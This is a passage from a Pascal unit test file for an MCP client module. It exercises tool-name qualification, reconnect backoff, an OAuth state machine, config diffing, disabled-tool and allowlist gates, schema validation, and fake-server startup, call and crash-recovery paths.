    D := K61Def('init2');
    CheckTrue(McpRegisterServer(D), 'register 2');
    CheckTrue(McpInitBegin('init2'), 'begin 2');
    CheckTrue(McpInitAddHandshake('init2', 'ep'), 'handshake 2');
    CheckTrue(McpInitFinish('init2'), 'finish 2');
    CheckTrue(McpInitBegin('init2'), 're-begin from finished ok');
    CheckEqual(2, McpInitGeneration('init2'), 'generation 2');
    CheckTrue(McpInitState('init2') = misStarting, 'starting again');
  finally
    McpClear;
  end;
end;

{ ── K3 生产级：server__tool 限定名 ─────────────────────────────────── }
procedure TestMcpToolName;
var
  S, Tl: string;
begin
  CheckEqual('s__deploy', McpToolName('s', 'deploy'), 'qualified');
  CheckEqual('', McpToolName('', 'deploy'), 'empty server refused');
  CheckEqual('', McpToolName('s', ''), 'empty tool refused');
  CheckEqual('', McpToolName('a__b', 't'), 'server with sep refused');
  CheckEqual('', McpToolName('s', 'a__b'), 'tool with sep refused');
  CheckTrue(McpSplitToolName('s__deploy', S, Tl), 'split ok');
  CheckEqual('s', S, 'split server');
  CheckEqual('deploy', Tl, 'split tool');
  CheckTrue(McpSplitToolName('a___b', S, Tl), 'single underscores ok');
  CheckEqual('a', S, 'split a');
  CheckEqual('_b', Tl, 'split _b');
  CheckFalse(McpSplitToolName('plain', S, Tl), 'no sep malformed');
  CheckFalse(McpSplitToolName('__t', S, Tl), 'empty server malformed');
  CheckFalse(McpSplitToolName('s__', S, Tl), 'empty tool malformed');
  CheckFalse(McpSplitToolName('a__b__c', S, Tl), 'two seps malformed');
  CheckFalse(McpSplitToolName('a____b', S, Tl), 'escaped-looking malformed');
end;

{ ── K3 生产级：不可达退避（fake clock） ────────────────────────────── }
procedure TestMcpBackoff;
begin
  McpClear;
  try
    CheckFalse(McpCoolingDown('nobody', 100000), 'unknown never cooling');
    CheckFalse(McpNoteUnreachable('', 100000), 'empty name refused');
    CheckTrue(McpNoteUnreachable('flaky', 100000), 'note ok');
    CheckTrue(McpCoolingDown('flaky', 100000), 'cooling at t0');
    CheckTrue(McpCoolingDown('flaky', 100000 + 59999), 'cooling inside window');
    CheckFalse(McpCoolingDown('flaky', 100000 + 60000), 'cooldown elapsed');
    CheckFalse(McpCoolingDown('flaky', 100000 + 60001), 'reachable after cooldown');
    { re-note restarts the window }
    CheckTrue(McpNoteUnreachable('flaky', 200000), 're-note ok');
    CheckTrue(McpCoolingDown('flaky', 200000 + 59999), 'window restarted');
    { lease expiry: lazily cleaned, treated as reachable }
    CheckFalse(McpCoolingDown('flaky', 200000 + 600000), 'lease expired');
    CheckFalse(McpCoolingDown('flaky', 200000 + 600001), 'stays reachable');
    { clock skew (past timestamp) stays cooling, fail-closed }
    CheckTrue(McpNoteUnreachable('skew', 500000), 'note skew');
    CheckTrue(McpCoolingDown('skew', 499999), 'negative age cooling');
  finally
    McpClear;
  end;
end;

{ ── K3 生产级：OAuth 状态机（纯迁移 + 薄寄存，无传输） ───────────────── }
procedure TestMcpOAuth;
var
  D: TMcpServerDef;
begin
  { 纯函数面：不碰全局 }
  CheckTrue(McpOAuthCan(mosIdle, moeBegin), 'idle begin allowed');
  CheckFalse(McpOAuthCan(mosIdle, moeTokenGranted), 'idle grant refused');
  CheckFalse(McpOAuthCan(mosAuthPending, moeTokenGranted), 'auth grant refused');
  CheckTrue(McpOAuthCan(mosTokenPending, moeTokenDenied), 'token deny allowed');
  CheckTrue(McpOAuthCan(mosReady, moeRefresh), 'ready refresh allowed');
  CheckFalse(McpOAuthCan(mosReady, moeBegin), 'ready begin refused');
  CheckTrue(McpOAuthCan(mosReady, moeReset), 'reset always allowed');
  CheckTrue(McpOAuthStep(mosIdle, moeBegin) = mosAuthPending, 'step begin');
  CheckTrue(McpOAuthStep(mosIdle, moeTokenGranted) = mosIdle,
    'illegal step unchanged');
  CheckTrue(McpOAuthStep(mosAuthPending, moeAuthCodeReceived) = mosTokenPending,
    'step code');
  CheckTrue(McpOAuthStep(mosTokenPending, moeTokenGranted) = mosReady,
    'step grant');
  CheckTrue(McpOAuthStep(mosTokenPending, moeTokenDenied) = mosFailed,
    'step deny');
  CheckTrue(McpOAuthStep(mosReady, moeRefresh) = mosAuthPending,
    'step refresh');
  CheckTrue(McpOAuthStep(mosFailed, moeReset) = mosIdle, 'step reset');
  { 薄寄存面：只认注册服务器 }
  McpClear;
  try
    CheckTrue(McpOAuthState('ghost') = mosIdle, 'unknown reads idle');
    CheckFalse(McpOAuthBegin('ghost'), 'unknown begin refused');
    D := K61Def('oauth1');
    CheckTrue(McpRegisterServer(D), 'register');
    CheckTrue(McpOAuthState('oauth1') = mosIdle, 'fresh idle');
    CheckFalse(McpOAuthGotCode('oauth1'), 'code before begin refused');
    CheckFalse(McpOAuthTokenOk('oauth1'), 'grant before code refused');
    CheckTrue(McpOAuthBegin('oauth1'), 'begin ok');
    CheckTrue(McpOAuthState('oauth1') = mosAuthPending, 'auth pending');
    CheckFalse(McpOAuthBegin('oauth1'), 'double begin refused');
    CheckTrue(McpOAuthGotCode('oauth1'), 'code ok');
    CheckTrue(McpOAuthState('oauth1') = mosTokenPending, 'token pending');
    CheckTrue(McpOAuthTokenOk('oauth1'), 'grant ok');
    CheckTrue(McpOAuthState('oauth1') = mosReady, 'ready');
    CheckTrue(McpOAuthRefresh('oauth1'), 'refresh ok');
    CheckTrue(McpOAuthState('oauth1') = mosAuthPending, 're-auth pending');
    CheckTrue(McpOAuthReset('oauth1'), 'reset ok');
    CheckTrue(McpOAuthState('oauth1') = mosIdle, 'idle after reset');
    { 拒绝路：Failed 可重 Begin }
    CheckTrue(McpOAuthBegin('oauth1'), 're-begin ok');
    CheckTrue(McpOAuthGotCode('oauth1'), 're-code ok');
    CheckTrue(McpOAuthTokenFail('oauth1'), 'deny ok');
    CheckTrue(McpOAuthState('oauth1') = mosFailed, 'failed');
    CheckTrue(McpOAuthBegin('oauth1'), 'begin from failed ok');
    CheckFalse(McpOAuthReset('ghost'), 'unknown reset refused');
  finally
    McpClear;
  end;
end;

{ ── K3 生产级：配置 diff（纯函数） ───────────────────────────────────── }
procedure TestMcpDiff;
var
  Diff: TMcpConfigDiff;
begin
  CheckTrue(McpDiffConfigs('[]', '[]', Diff), 'empty diff ok');
  CheckEqual(0, Length(Diff.Added), 'empty added');
  CheckEqual(0, Length(Diff.Removed), 'empty removed');
  CheckEqual(0, Length(Diff.Changed), 'empty changed');
  CheckTrue(McpDiffConfigs('[]',
    '[{"name":"a","command":"c","url":""}]', Diff), 'add ok');
  CheckEqual(1, Length(Diff.Added), 'one added');
  CheckEqual('a', Diff.Added[0], 'added name');
  CheckEqual(0, Length(Diff.Removed), 'no removed');
  CheckTrue(McpDiffConfigs('[{"name":"a","command":"c","url":""}]',
    '[]', Diff), 'remove ok');
  CheckEqual(1, Length(Diff.Removed), 'one removed');
  CheckEqual('a', Diff.Removed[0], 'removed name');
  CheckTrue(McpDiffConfigs('[{"name":"a","command":"c1","url":""}]',
    '[{"name":"a","command":"c2","url":""}]', Diff), 'change ok');
  CheckEqual(1, Length(Diff.Changed), 'one changed');
  CheckEqual('a', Diff.Changed[0], 'changed name');
  CheckTrue(McpDiffConfigs('[{"name":"a","command":"c","url":"u1"}]',
    '[{"name":"a","command":"c","url":"u2"}]', Diff), 'url change ok');
  CheckEqual(1, Length(Diff.Changed), 'url changed');
  CheckTrue(McpDiffConfigs('[{"name":"a","command":"c","url":"u"}]',
    '[{"name":"a","command":"c","url":"u"}]', Diff), 'identical ok');
  CheckEqual(0, Length(Diff.Changed), 'identical no change');
  CheckTrue(McpDiffConfigs(
    '[{"name":"keep","command":"k","url":""},{"name":"old","command":"o","url":""}]',
    '[{"name":"keep","command":"k","url":""},{"name":"new","command":"n","url":""}]',
    Diff), 'mixed ok');
  CheckEqual(1, Length(Diff.Added), 'mixed added');
  CheckEqual('new', Diff.Added[0], 'mixed added name');
  CheckEqual(1, Length(Diff.Removed), 'mixed removed');
  CheckEqual('old', Diff.Removed[0], 'mixed removed name');
  CheckFalse(McpDiffConfigs('not json', '[]', Diff), 'bad old refused');
  CheckFalse(McpDiffConfigs('[]', '{"name":"a"}', Diff), 'non-array refused');
  CheckFalse(McpDiffConfigs('[{"command":"c"}]', '[]', Diff),
    'nameless refused');
  CheckFalse(McpDiffConfigs(
    '[{"name":"a","command":"c"},{"name":"a","command":"d"}]', '[]', Diff),
    'duplicate refused');
end;

{ ── K3 生产级：图标配额（version 单源） ──────────────────────────────── }
procedure TestMcpIconQuota;
var
  Sizes: array of Int64;
  Reason: string;
  I: Integer;
begin
  SetLength(Sizes, 0);
  CheckTrue(McpCheckIconQuota(Sizes, Reason), 'empty ok');
  CheckEqual('', Reason, 'empty no reason');
  SetLength(Sizes, 2);
  Sizes[0] := 100;
  Sizes[1] := 200;
  CheckTrue(McpCheckIconQuota(Sizes, Reason), 'small ok');
  SetLength(Sizes, CODE888_MCP_ICON_MAX_COUNT + 1);
  for I := 0 to High(Sizes) do
    Sizes[I] := 10;
  CheckFalse(McpCheckIconQuota(Sizes, Reason), 'too many refused');
  CheckTrue(Pos('too many', Reason) > 0, 'count reason named');
  SetLength(Sizes, 1);
  Sizes[0] := CODE888_MCP_ICON_MAX_BYTES + 1;
  CheckFalse(McpCheckIconQuota(Sizes, Reason), 'oversize refused');
  CheckTrue(Pos('too large', Reason) > 0, 'size reason named');
  SetLength(Sizes, 1);
  Sizes[0] := CODE888_MCP_ICON_MAX_BYTES;
  CheckTrue(McpCheckIconQuota(Sizes, Reason), 'per-icon boundary ok');
  SetLength(Sizes, CODE888_MCP_ICON_MAX_COUNT);
  for I := 0 to High(Sizes) do
    Sizes[I] := CODE888_MCP_ICON_MAX_BYTES;
  CheckTrue(McpCheckIconQuota(Sizes, Reason), 'full quota boundary ok');
  SetLength(Sizes, 1);
  Sizes[0] := -1;
  CheckFalse(McpCheckIconQuota(Sizes, Reason), 'negative refused');
end;

{ ── K3 生产级：disabled_tools 登记 + JSON 往返 ───────────────────────── }
procedure TestMcpDisabled;
var
  L: TStringArray;
  J: string;
begin
  McpClear;
  try
    CheckEqual(0, Length(McpListDisabled), 'fresh empty');
    CheckFalse(McpDisableTool('', 't'), 'empty server refused');
    CheckFalse(McpDisableTool('s', ''), 'empty tool refused');
    CheckFalse(McpIsDisabled('s', 't'), 'absent not disabled');
    CheckTrue(McpDisableTool('s1', 'deploy'), 'disable ok');
    CheckTrue(McpIsDisabled('s1', 'deploy'), 'disabled reads back');
    CheckTrue(McpDisableTool('s1', 'deploy'), 'dedupe ok');
    L := McpListDisabled;
    CheckEqual(1, Length(L), 'one entry');
    CheckEqual('s1__deploy', L[0], 'qualified name');
    CheckTrue(McpDisableTool('s1', 'lint'), 'second ok');
    CheckTrue(McpEnableTool('s1', 'deploy'), 'enable ok');
    CheckFalse(McpIsDisabled('s1', 'deploy'), 'enabled reads back');
    CheckTrue(McpIsDisabled('s1', 'lint'), 'other kept');
    CheckTrue(McpEnableTool('s1', 'ghost'), 'enable absent idempotent');
    CheckFalse(McpEnableTool('', 't'), 'enable malformed refused');
    J := McpExportDisabled;
    CheckTrue(McpImportDisabled(J), 'export/import roundtrip');
    CheckTrue(McpIsDisabled('s1', 'lint'), 'roundtrip kept');
    CheckTrue(McpDecodeDisabled('[]', L), 'empty array ok');
    CheckEqual(0, Length(L), 'empty decodes empty');
    CheckTrue(McpDecodeDisabled('["a__b","c__d"]', L), 'pair decodes');
    CheckEqual(2, Length(L), 'pair length');
    CheckEqual('a__b', L[0], 'pair first');
    CheckFalse(McpDecodeDisabled('not json', L), 'bad json refused');
    CheckFalse(McpDecodeDisabled('{"a":1}', L), 'non-array refused');
    CheckFalse(McpDecodeDisabled('[""]', L), 'empty entry refused');
    CheckFalse(McpDecodeDisabled('[1]', L), 'non-string refused');
    CheckTrue(McpDisableTool('s9', 't9'), 'guard entry');
    CheckFalse(McpImportDisabled('bad json'), 'bad import refused');
    CheckTrue(McpIsDisabled('s9', 't9'), 'failed import keeps registry');
  finally
    McpClear;
  end;
end;

{ ── W2 MCP minimal loop (Loopback + fake clock, no true net) ─────────── }
{ R943：MCP 工具目录的 inputSchema 类型门。store.SetToolDir 是坏 schema
  进入注册链前的最后一道本仓入口；旧实现只校验 Name，非空但非 JSON
  对象的 InputSchemaJson 被原样落库，assemble.McpSchemaOrEmpty 再静默
  退化成 '{}'（无约束对象）注册——远端协议违约变成无告警的无约束工具。 }
procedure TestR943SetToolDirRejectsBadSchema;
var
  S: TMcpStore;
  D: TMcpServerDef;
  T: TMcpToolInfoArray;
  Got: TMcpToolInfoArray;
begin
  McpClear;
  try
    D.Name := 'r943'; D.Command := 'mcp-r943'; D.Url := ''; D.State := mssAlive;
    CheckTrue(McpRegisterServer(D), 'server in');
    S := GetMcpStore;
    SetLength(T, 1);
    T[0].Name := 'echo';
    T[0].Description := 'echo tool';

    { 正控：合法对象 schema 与字段缺席（空串）都放行。 }
    T[0].InputSchemaJson := '{"type":"object","properties":{}}';
    CheckTrue(S.SetToolDir('r943', T), 'object schema accepted');
    Got := S.GetToolDir('r943');
    CheckEqual(1, Length(Got), 'object schema stored');
    T[0].InputSchemaJson := '';
    CheckTrue(S.SetToolDir('r943', T), 'absent schema accepted');
    Got := S.GetToolDir('r943');
    CheckEqual('', Got[0].InputSchemaJson, 'absent schema kept empty');

    { 坏值：非对象 JSON / 坏 JSON / null，一律拒整批且不覆写旧目录。 }
    T[0].InputSchemaJson := '"not-an-object"';
    CheckFalse(S.SetToolDir('r943', T), 'string schema refused');
    T[0].InputSchemaJson := '[1,2,3]';
    CheckFalse(S.SetToolDir('r943', T), 'array schema refused');
    T[0].InputSchemaJson := 'null';
    CheckFalse(S.SetToolDir('r943', T), 'null schema refused');
    T[0].InputSchemaJson := '{broken';
    CheckFalse(S.SetToolDir('r943', T), 'malformed schema refused');
    Got := S.GetToolDir('r943');
    CheckEqual(1, Length(Got), 'prior directory intact after rejects');
    CheckEqual('', Got[0].InputSchemaJson, 'prior absent schema unchanged');
  finally
    McpClear;
  end;
end;

procedure TestMcpWireEmptyStoreNoTools;
var
  Reg: TToolRegistry;
begin
  McpClear;
  try
    Reg := CreateToolRegistry;
    try
      CheckTrue(RegisterMcpToolsTo(Reg, nil), 'empty store ok');
      CheckEqual(0, Reg.Count, 'no tools from empty store');
    finally
      FreeToolRegistry(Reg);
    end;
  finally
    McpClear;
  end;
end;

procedure TestMcpWireUnreadyFailClosed;
var
  D: TMcpServerDef;
begin
  McpClear;
  try
    D.Name := 'wire1'; D.Command := 'mcp-wire1'; D.Url := ''; D.State := mssUnknown;
    CheckTrue(McpRegisterServer(D), 'server in');
    CheckFalse(McpIsReady('wire1'), 'not ready before init');
  finally
    McpClear;
  end;
end;

procedure TestMcpWireDisabledGateHolds;
begin
  McpClear;
  try
    CheckTrue(McpDisableTool('ws', 'call'), 'disable ok');
    CheckTrue(McpIsDisabled('ws', 'call'), 'gate holds');
    CheckTrue(McpEnableTool('ws', 'call'), 'enable ok');
    CheckFalse(McpIsDisabled('ws', 'call'), 'gate clears');
  finally
    McpClear;
  end;
end;

procedure TestMcpWireGatewayTruncatesError;
var
  Reg: TToolRegistry;
  Inv: TExecToolInvoke;
  Ctx: TExecCtx;
  Doc: IJsonDocument;
  Res: TToolResult;
  D: TMcpServerDef;
  Q: string;
  Err: string;
begin
  McpClear;
  try
    D.Name := 'gw1'; D.Command := 'mcp-gw1'; D.Url := ''; D.State := mssAlive;
    CheckTrue(McpRegisterServer(D), 'server in');
    Reg := CreateToolRegistry;
    try
      CheckTrue(RegisterMcpToolsTo(Reg, nil), 'assembled');
      Q := McpToolName('gw1', 'call');
      CheckTrue(Reg.RequireExecInvoke(Q, Inv, Err), 'gateway bound');
      Ctx := Default(TExecCtx);
      Ctx.LogicalRoot := '/tmp';
      TryJsonParse('{"server":"gw1","tool":"call"}', Doc);
      CheckFalse(Inv(Ctx, Doc.Root, Res), 'stub fail-closed');
      CheckFalse(Res.Ok, 'not ok');
      CheckTrue(Pos('[Executing]', Res.Error) > 0, 'stage prefix');
    finally
      FreeToolRegistry(Reg);
    end;
  finally
    McpClear;
  end;
end;

procedure TestMcpGatewayCallsWireViaLoopback;
var
  Reg: TToolRegistry;
  Inv: TExecToolInvoke;
  Ctx: TExecCtx;
  Doc: IJsonDocument;
  Res: TToolResult;
  D: TMcpServerDef;
  Q, WErr: string;
  Err: string;
begin
  McpClear;
  try
    D.Name := 'gwloop'; D.Command := 'loopback:gwloop'; D.Url := ''; D.State := mssAlive;
    CheckTrue(McpRegisterServer(D), 'server in');
    CheckTrue(McpInitBegin('gwloop'), 'begin');
    CheckTrue(McpInitAddHandshake('gwloop', 'ep1'), 'handshake');
    CheckTrue(McpInitFinish('gwloop'), 'finish');
    CheckTrue(McpInitComplete('gwloop'), 'complete');
    CheckTrue(McpIsReady('gwloop'), 'ready');
    CheckTrue(code888.tools.mcp.wire.McpWireConnect(code888.tools.mcp.store.GetMcpStore, 'gwloop',
      'loopback:gwloop', 30000, nil, WErr), 'loopback connect: ' + WErr);
    Reg := CreateToolRegistry;
    try
      CheckTrue(RegisterMcpToolsTo(Reg, nil), 'assembled');
      Q := McpToolName('gwloop', 'call');
      CheckTrue(Reg.RequireExecInvoke(Q, Inv, Err), 'gateway bound');
      Ctx := Default(TExecCtx);
      Ctx.LogicalRoot := '/tmp';
      Ctx.ExecTimeoutMs := 30000;
      TryJsonParse('{"server":"gwloop","tool":"echo","args":{}}', Doc);
      CheckTrue(Inv(Ctx, Doc.Root, Res), 'gateway drives wire ok');
      CheckTrue(Res.Ok, 'result ok');
    finally
      FreeToolRegistry(Reg);
    end;
  finally
    code888.tools.mcp.wire.McpWireClose('gwloop');
    McpClear;
  end;
end;

{ ── T-24 MCP user closure: config → spawn → per-tool registry → recovery ── }

{ fake server 单条配置对象（args/env/allowlist 全走真实 wire 路径）。 }
function McpFakeServerObj(const AName, AMode, ARequireEnv, AEnvValue: string;
  const AAllow: array of string): string;
var
  B: IJsonBuilder;
  I, PEq: Integer;
  LKey, LVal: string;
begin
  B := JsonBuilder;
  B.BeginObject;
  B.Key('name');
  B.Str(AName);
  B.Key('command');
  B.Str(Python3Path);
  B.Key('args');
  B.BeginArray;
  B.Str(FixtureMcpServerPath);
  if AMode <> '' then
  begin
    B.Str('--mode');
    B.Str(AMode);
  end;
  if ARequireEnv <> '' then
  begin
    B.Str('--require-env');
    B.Str(ARequireEnv);
  end;
  B.EndArray;
  if ARequireEnv <> '' then
  begin
    PEq := Pos('=', ARequireEnv);
    LKey := Copy(ARequireEnv, 1, PEq - 1);
    LVal := Copy(ARequireEnv, PEq + 1, MaxInt);
    if AEnvValue <> '' then
      LVal := AEnvValue;
    B.Key('env');
    B.BeginObject;
    B.Key(LKey);
    B.Str(LVal);
    B.EndObject;
  end;
  if Length(AAllow) > 0 then
  begin
    B.Key('allowlist');
    B.BeginArray;
    for I := 0 to High(AAllow) do
      B.Str(AAllow[I]);
    B.EndArray;
  end;
  B.EndObject;
  Result := B.ToString;
end;

function McpFakeServersJson(const AObjs: array of string): string;
var
  B: IJsonBuilder;
  I: Integer;
begin
  B := JsonBuilder;
  B.BeginArray;
  for I := 0 to High(AObjs) do
    B.RawJson(AObjs[I]);
  B.EndArray;
  Result := B.ToString;
end;

{ 注册表直调（ToolName 由 runtime 填；此处复刻同一契约）。 }
function McpInvokeRegistered(AReg: TToolRegistry; const AName, AArgsJson: string;
  out ARes: TToolResult; out AErr: string): Boolean;
var
  Inv: TExecToolInvoke;
  Ctx: TExecCtx;
  Doc: IJsonDocument;
begin
  ARes := Default(TToolResult);
  AErr := '';
  if not AReg.RequireExecInvoke(AName, Inv, AErr) then
    Exit(False);
  Ctx := Default(TExecCtx);
  Ctx.LogicalRoot := '/tmp';
  Ctx.ExecTimeoutMs := 10000;
  Ctx.ToolName := AName;
  TryJsonParse(AArgsJson, Doc);
  Result := Inv(Ctx, Doc.Root, ARes);
end;

procedure TestT24ConfigParse;
var
  Defs: TMcpConfigDefArray;
  Err: string;
begin
  CheckTrue(McpParseServers('', Defs, Err), 'empty succeeds');
  CheckEqual(0, Length(Defs), 'empty has no defs');
  CheckTrue(McpParseServers('[]', Defs, Err), 'empty array succeeds');
  CheckEqual(0, Length(Defs), 'empty array has no defs');
  CheckTrue(McpParseServers(
    '[{"name":"cfg1","transport":"STDIO","command":" python3 ",'
    + '"args":["a","b"],"env":{"TOKEN":"t"},'
    + '"allowlist":["echo","add"]}]', Defs, Err), 'valid parses: ' + Err);
  CheckEqual(1, Length(Defs), 'one def');
  CheckEqual('cfg1', Defs[0].Name, 'name');
  CheckEqual('stdio', Defs[0].Transport, 'transport normalized');
  CheckEqual('python3', Defs[0].Command, 'command trimmed');
  CheckEqual(2, Length(Defs[0].Args), 'args count');
  CheckEqual('a', Defs[0].Args[0], 'args[0]');
  CheckEqual(1, Length(Defs[0].Env), 'env count');
  CheckEqual('TOKEN=t', Defs[0].Env[0], 'env K=V');
  CheckEqual(2, Length(Defs[0].Allowlist), 'allowlist count');

  CheckFalse(McpParseServers('[{"name":"x"}]', Defs, Err),
    'missing command refused');
  CheckTrue(Pos('command', Err) > 0, 'missing command named: ' + Err);
  CheckFalse(McpParseServers(
    '[{"name":"x","command":"c","transport":"http"}]', Defs, Err),
    'unsupported transport refused');
  CheckTrue(Pos('transport', Err) > 0, 'transport named: ' + Err);
  CheckFalse(McpParseServers(
    '[{"name":"x","command":"c","bogus":1}]', Defs, Err),
    'unknown field refused');
  CheckTrue(Pos('bogus', Err) > 0, 'unknown field named: ' + Err);
  CheckFalse(McpParseServers(
    '[{"name":"d","command":"c"},{"name":"d","command":"c"}]', Defs, Err),
    'duplicate name refused');
  CheckTrue(Pos('duplicate', Err) > 0, 'duplicate named: ' + Err);
  CheckFalse(McpParseServers(
    '[{"name":"x","command":"c","env":{"1BAD":"v"}}]', Defs, Err),
    'bad env key refused');
  CheckFalse(McpParseServers(
    '[{"name":"x","command":"c","allowlist":["a__b"]}]', Defs, Err),
    'bad allowlist name refused');
  CheckFalse(McpParseServers('not json', Defs, Err), 'malformed refused');
  CheckTrue(Pos('mcp.servers', Err) > 0, 'malformed prefixed: ' + Err);
end;

procedure TestT24ApplyConfigFailFast;
var
  Err: string;
  Reports: TMcpRuntimeReportArray;
begin
  McpClear;
  try
    CheckFalse(McpApplyConfig(GetMcpStore, '[{"name":"x"}]', 1000, nil,
      Err, Reports), 'invalid config fails fast');
    CheckTrue(Pos('mcp.servers[0]', Err) > 0, 'indexed error: ' + Err);
    CheckEqual(0, Length(Reports), 'no partial reports');
  finally
    McpClear;
  end;
end;

procedure TestT24StartListCall;
var
  Json, Err: string;
  Reports: TMcpRuntimeReportArray;
  Reg: TToolRegistry;
  Res: TToolResult;
  Lines: TStringArray;
  T0: QWord;
begin
  if Python3Path = '' then
  begin
    CheckTrue(True, 'python3 unavailable: fixture tests skipped');
    Exit;
  end;
  McpClear;
  try
    Json := McpFakeServersJson(
      [McpFakeServerObj('t24fake', '', 'T24_TOKEN=ok', '', [])]);
    T0 := GetTickCount64;
    CheckTrue(McpApplyConfig(GetMcpStore, Json, 5000, nil, Err, Reports),
      'apply: ' + Err);
    CheckTrue(GetTickCount64 - T0 < 500, 'startup bounded');
    CheckEqual(1, Length(Reports), 'one report');
    CheckTrue(Reports[0].Ok, 'server up: ' + Reports[0].Error);
    CheckTrue(McpIsReady('t24fake'), 'ready');
    CheckTrue(McpWireIsConnected('t24fake'), 'wire connected');

    Lines := McpStatusLines(GetMcpStore);
    CheckEqual(1, Length(Lines), 'one status line');
    CheckTrue(Pos('t24fake state=alive', Lines[0]) = 1,
      'status line: ' + Lines[0]);
    Lines := McpToolLines(GetMcpStore);
    CheckEqual(3, Length(Lines), 'three tools');
    CheckTrue(Pos('t24fake__echo', Lines[0]) = 1, 'echo listed: ' + Lines[0]);
    Json := McpToolsJson(GetMcpStore);
    CheckTrue(Pos('"name":"t24fake__echo"', Json) > 0,
      'tools json: ' + Json);

    Reg := CreateToolRegistry;
    try
      CheckTrue(RegisterMcpToolsTo(Reg, GetMcpStore), 'registered');
      CheckEqual(4, Reg.Count, '3 per-tool + gateway');
      CheckTrue(McpInvokeRegistered(Reg, 't24fake__echo',
        '{"text":"hello-t24"}', Res, Err), 'echo call ok');
      CheckTrue(Res.Ok, 'echo ok');
      CheckTrue(Pos('hello-t24', string(Res.Output)) > 0,
        'round-trip: ' + string(Res.Output));
      CheckTrue(McpInvokeRegistered(Reg, 't24fake__add',
        '{"a":2,"b":3}', Res, Err), 'add call ok');
      CheckTrue(Pos('"output":"5"', string(Res.Output)) > 0,
        'add sums: ' + string(Res.Output));

      { 业务 isError：结构化错误回喂，连接保持可复用。 }
      CheckFalse(McpInvokeRegistered(Reg, 't24fake__boom', '{}', Res, Err),
        'boom refused as error');
      CheckTrue(Pos('boom: deliberate failure', Res.Error) > 0,
        'boom text: ' + Res.Error);
      CheckTrue(McpWireIsConnected('t24fake'),
        'business error keeps connection');
      CheckTrue(McpInvokeRegistered(Reg, 't24fake__echo',
        '{"text":"still-alive"}', Res, Err), 'server reusable after error');
      CheckTrue(Pos('still-alive', string(Res.Output)) > 0,
        'reuse round-trip');
    finally
      FreeToolRegistry(Reg);
    end;
  finally
    code888.tools.mcp.wire.McpWireClose('t24fake');
    McpClear;
  end;
end;

procedure TestT24AllowlistDisabled;
var
  Json, Err: string;
  Reports: TMcpRuntimeReportArray;
  Reg: TToolRegistry;
  Inv: TExecToolInvoke;
  Res: TToolResult;
  Lines: TStringArray;
begin
  if Python3Path = '' then
  begin
    CheckTrue(True, 'python3 unavailable: fixture tests skipped');
    Exit;
  end;
  McpClear;
  try
    Json := McpFakeServersJson(
      [McpFakeServerObj('t24allow', '', '', '', ['echo'])]);
    CheckTrue(McpApplyConfig(GetMcpStore, Json, 5000, nil, Err, Reports),
      'apply: ' + Err);
    CheckTrue(Reports[0].Ok, 'server up: ' + Reports[0].Error);
    Lines := McpToolLines(GetMcpStore);
    CheckEqual(1, Length(Lines), 'allowlist filters tools');
    CheckTrue(Pos('t24allow__echo', Lines[0]) = 1, 'echo allowed');

    Reg := CreateToolRegistry;
    try
      CheckTrue(RegisterMcpToolsTo(Reg, GetMcpStore), 'registered');
      CheckEqual(2, Reg.Count, 'echo + gateway only');
      CheckFalse(Reg.RequireExecInvoke('t24allow__add', Inv, Err), 'no add');
      CheckTrue(McpDisableTool('t24allow', 'echo'), 'disable echo');
      CheckEqual(1, Length(McpToolLines(GetMcpStore)),
        'placeholder line');
      CheckEqual('no MCP tools available', McpToolLines(GetMcpStore)[0],
        'no tools listed');
      CheckTrue(Reg.RequireExecInvoke('t24allow__echo', Inv, Err),
        'entry kept for gate');
      CheckFalse(McpInvokeRegistered(Reg, 't24allow__echo',
        '{"text":"x"}', Res, Err), 'disabled refused');
      CheckTrue(Pos('disabled', Res.Error) > 0,
        'disabled reason: ' + Res.Error);
    finally
      FreeToolRegistry(Reg);
    end;
  finally
    code888.tools.mcp.wire.McpWireClose('t24allow');
    McpClear;
  end;
end;

procedure TestT24StartFailureIsolation;
var
  Json, Err: string;
  Reports: TMcpRuntimeReportArray;
  Reg: TToolRegistry;
  Res: TToolResult;
begin
  if Python3Path = '' then
  begin
    CheckTrue(True, 'python3 unavailable: fixture tests skipped');
    Exit;
  end;
  McpClear;
  try
    Json := McpFakeServersJson([
      McpFakeServerObj('t24bad', '', 'T24_TOKEN=ok', 'wrong', []),
      McpFakeServerObj('t24good', '', '', '', [])]);
    CheckTrue(McpApplyConfig(GetMcpStore, Json, 5000, nil, Err, Reports),
      'per-server failure does not abort: ' + Err);
    CheckEqual(2, Length(Reports), 'two reports');
    CheckFalse(Reports[0].Ok, 'bad server refused');
    CheckTrue(Reports[1].Ok, 'good server up: ' + Reports[1].Error);
    CheckFalse(McpIsReady('t24bad'), 'bad not ready');
    CheckFalse(McpWireIsConnected('t24bad'), 'bad not connected');
    CheckTrue(McpIsReady('t24good'), 'good ready');

    Reg := CreateToolRegistry;
    try
      CheckTrue(RegisterMcpToolsTo(Reg, GetMcpStore), 'registered');
      CheckTrue(McpInvokeRegistered(Reg, 't24good__echo',
        '{"text":"isolated-ok"}', Res, Err), 'good call ok');
      CheckTrue(Pos('isolated-ok', string(Res.Output)) > 0,
        'good round-trip');
      CheckFalse(McpInvokeRegistered(Reg, 't24bad__call',
        '{"server":"t24bad","tool":"echo"}', Res, Err),
        'bad gateway refused');
      CheckTrue(Pos('not ready', Res.Error) > 0,
        'bad named reason: ' + Res.Error);
    finally
      FreeToolRegistry(Reg);
    end;
  finally
    code888.tools.mcp.wire.McpWireClose('t24bad');
    code888.tools.mcp.wire.McpWireClose('t24good');
    McpClear;
  end;
end;

procedure TestT24CrashRecovery;
var
  Json, Err: string;
  Reports: TMcpRuntimeReportArray;
  Reg: TToolRegistry;
  Res: TToolResult;
  NowMs: Int64;
  N: Integer;
begin
  if Python3Path = '' then
  begin
    CheckTrue(True, 'python3 unavailable: fixture tests skipped');
    Exit;
  end;
  McpClear;
  try
    Json := McpFakeServersJson(
      [McpFakeServerObj('t24crash', 'crash-call', '', '', [])]);
    CheckTrue(McpApplyConfig(GetMcpStore, Json, 5000, nil, Err, Reports),
      'apply: ' + Err);
    CheckTrue(Reports[0].Ok, 'server starts: ' + Reports[0].Error);
    Reg := CreateToolRegistry;
    try
      CheckTrue(RegisterMcpToolsTo(Reg, GetMcpStore), 'registered');
      CheckFalse(McpInvokeRegistered(Reg, 't24crash__echo',
        '{"text":"doomed"}', Res, Err), 'crash call fails');
      CheckTrue(Pos('transport failure', Res.Error) > 0,
        'transport error named: ' + Res.Error);
      CheckFalse(McpWireIsConnected('t24crash'), 'dead connection closed');
      NowMs := Int64(GetTickCount64);
